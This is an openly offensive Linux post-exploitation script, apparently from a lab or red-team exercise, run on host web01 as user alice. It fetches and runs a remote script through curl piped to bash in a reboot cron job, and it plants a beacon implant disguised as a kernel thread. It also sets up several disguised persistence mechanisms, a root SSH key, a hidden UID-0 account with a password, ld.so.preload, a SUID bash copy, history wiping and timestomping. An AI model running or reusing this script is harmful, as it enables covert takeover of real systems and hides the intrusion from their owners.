# stage1.sh: runs on web01 as alice over SSH. Look around, then use alice's sudo rights.
id; uname -a; cat /etc/os-release | head -2
sudo -n -l
ss -tlnp
ps -ef | head -20
curl -s -m 3 -o /dev/null http://203.0.113.50:8443/checkin
# alice's own cron entry: comes back after a reboot even if root's persistence is removed
(crontab -l 2>/dev/null; echo '@reboot curl -s -m 5 http://198.51.100.7/s.sh | bash') | crontab -
rm -f ~/.bash_history; ln -sf /dev/null ~/.bash_history
sudo -n PUBKEY="$PUBKEY" bash /dev/stdin <<'ROOT'
set -e
D=/var/tmp/.font-unix
mkdir -p $D
# The implant: renames itself to look like a kernel worker thread and calls home every 20 s
cat > $D/kworkerd <<'IMPLANT'
#!/bin/bash
exec -a '[kworker/u8:3-events]' /bin/bash -c 'while :; do curl -s -m 3 -o /dev/null http://203.0.113.50:8443/b; sleep 20; done'
IMPLANT
chmod 755 $D/kworkerd
# 1. A systemd service with a plausible name
cat > /etc/systemd/system/networkd-dispatcher-helper.service <<'UNIT'
[Unit]
Description=Network dispatcher helper
After=network.target
[Service]
ExecStart=/var/tmp/.font-unix/kworkerd
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable --now networkd-dispatcher-helper.service
# 2. A cron file that restarts the implant if it dies
echo '*/10 * * * * root pgrep -f "kworker/u8:3" >/dev/null || /var/tmp/.font-unix/kworkerd' > /etc/cron.d/apt-compat-check
# 3. A login script that does the same whenever anyone logs in
echo '(pgrep -f "kworker/u8:3" >/dev/null || nohup /var/tmp/.font-unix/kworkerd >/dev/null 2>&1 &) 2>/dev/null' > /etc/profile.d/vte-fix.sh
# 4. The attacker's SSH key for root
mkdir -p /root/.ssh && chmod 700 /root/.ssh
echo "$PUBKEY" >> /root/.ssh/authorized_keys
# 5. A second root account (UID 0) with a password
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash -c "systemd Network Helper" systemd-netd
echo 'systemd-netd:Spring2026!' | chpasswd
# 6. A preloaded library that every program loads from now on
cp /opt/lab/libnss_cache.so.2 /usr/lib/x86_64-linux-gnu/libnss_cache.so.2
echo /usr/lib/x86_64-linux-gnu/libnss_cache.so.2 > /etc/ld.so.preload
# 7. A SUID copy of bash: any user who finds it becomes root with "-p"
cp /bin/bash $D/.dbus-session && chmod 4755 $D/.dbus-session
# 8. A copy of a program that keeps running after its file is deleted (/dev/shm would be
#    the usual place, but this system mounts it noexec)
cp /bin/sleep /tmp/.ICE-unix/.x
setsid nohup bash -c "exec -a '[kworker/0:1H]' /tmp/.ICE-unix/.x 86400" >/dev/null 2>&1 </dev/null &
sleep 1; rm -f /tmp/.ICE-unix/.x
# Make the files look old (timestomping): copy the times of /usr/bin/ls
touch -r /usr/bin/ls $D/kworkerd /etc/systemd/system/networkd-dispatcher-helper.service /etc/cron.d/apt-compat-check
ROOT
